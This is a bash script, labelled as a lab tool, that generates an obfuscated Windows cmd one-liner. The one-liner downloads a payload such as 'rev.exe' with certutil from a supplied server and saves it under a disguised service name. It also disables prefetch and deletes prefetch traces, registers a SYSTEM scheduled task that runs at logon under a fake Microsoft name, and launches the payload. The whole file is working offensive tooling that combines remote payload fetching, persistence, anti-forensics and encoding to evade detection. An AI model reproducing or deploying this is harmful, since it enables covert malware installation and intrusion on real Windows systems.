#!/usr/bin/env bash
# lab-cradle-v3.sh — certutil cradle + scheduled-task persistence + prefetch scrub.
# Destination: C:\ProgramData\Microsoft\Windows\Caches\svc.exe
# Task:       Microsoft\Windows\DeviceSync\DeviceSyncSvc (onlogon, SYSTEM)
# Usage:      ./lab-cradle-v3.sh <http-server-url> <payload-name>
# Example:    ./lab-cradle-v3.sh http://192.168.56.10:8000 rev.exe

set -euo pipefail
if [[ $# -ne 2 ]]; then
  echo "usage: $0 <url> <payload-name>" >&2
  exit 1
fi

URL="$1"; PAYLOAD="$2"
[[ "$URL" == */ ]] || URL="$URL/"

DEST='C:\ProgramData\Microsoft\Windows\Caches\svc.exe'
PF_NAME='SVC.EXE'
TASK_FOLDER='Microsoft\Windows\DeviceSync'
TASK_NAME='DeviceSyncSvc'
TASK_PATH="${TASK_FOLDER}\\${TASK_NAME}"

MARK='Qw9Z7x1v3b5n0m2Lk8JhGfDsApOiUyTrEeWq=+.P-_:/\CZ'
[[ ${#MARK} -eq 64 ]] || { echo "MARK must be 64 chars" >&2; exit 1; }

CLEAN=".certutil@-urlcache@-split@-f@${URL}${PAYLOAD}@${DEST}+AND+"
CLEAN+="reg@add@\"HKLM\\SYSTEM\\CurrentControlSet\\Control\\Session@Manager\\Memory@Management\\PrefetchParameters\"@/v@EnablePrefetcher@/t@REG_DWORD@/d@0@/f+AND+"
CLEAN+="del@/f@/q@\"C:\\Windows\\Prefetch\\${PF_NAME}*\"+AND+"
CLEAN+="schtasks@/create@/tn@\"${TASK_PATH}\"@/tr@\"${DEST}\"@/sc@onlogon@/ru@SYSTEM@/rl@HIGHEST@/f+AND+"
CLEAN+="start@\"\"@${DEST}+AND+exit"

INDICES=()
for ((i = 0; i < ${#CLEAN}; i++)); do
  ch="${CLEAN:$i:1}"
  case "$ch" in '!'|'%'|'^'|'&'|'|'|'<'|'>') continue ;; esac
  idx=-1
  for ((j = 0; j < 64; j++)); do
    [[ "${MARK:$j:1}" == "$ch" ]] && { idx=$j; break; }
  done
  [[ $idx -ge 0 ]] || { echo "char '$ch' not in MARK" >&2; exit 1; }
  INDICES+=("$idx")
done

printf 'cmd /v:on /q /c "set Mark=%s& set Text=.& (for %%t in (%s) do set Text=!Text!!Mark:~%%t,1!) & set Text=!Text:@= !& set Text=!Text:+AND+=^^^&^^^&!& cmd /c !Text:~1!"\n' \
  "$MARK" "${INDICES[*]}"